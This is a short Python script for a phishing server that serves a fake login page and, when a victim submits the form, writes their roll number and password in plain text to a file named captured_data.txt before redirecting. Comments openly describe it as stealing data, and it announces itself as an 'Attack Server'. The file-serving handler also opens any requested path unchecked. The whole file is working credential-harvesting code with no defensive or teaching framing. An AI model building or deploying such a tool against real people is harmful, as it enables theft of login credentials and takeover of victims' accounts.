from http.server import BaseHTTPRequestHandler, HTTPServer
import urllib.parse

class PhishingServer(BaseHTTPRequestHandler):
    # This shows the login page
    def do_GET(self):
        if self.path == '/':
            self.path = '/login.html'
        try:
            with open(self.path[1:], 'rb') as file:
                self.send_response(200)
                self.send_header('Content-type', 'text/html')
                self.end_headers()
                self.wfile.write(file.read())
        except FileNotFoundError:
            self.send_response(404)
            self.end_headers()

    # This steals the data when they click Login
    def do_POST(self):
        content_length = int(self.headers['Content-Length'])
        post_data = self.rfile.read(content_length).decode('utf-8')
        data = urllib.parse.parse_qs(post_data)

        # Save to text file
        with open("captured_data.txt", "a") as f:
            roll = data.get('roll_no', [''])[0]
            password = data.get('pass', [''])[0]
            f.write(f"Captured -> Roll: {roll} | Password: {password}\n")

        # Fake redirect to Google
        self.send_response(301)
        self.send_header('Location', '/')
        self.end_headers()

print("🚨 Attack Server Running! Open your browser to http://localhost:8000 🚨")
HTTPServer(('localhost', 8000), PhishingServer).serve_forever()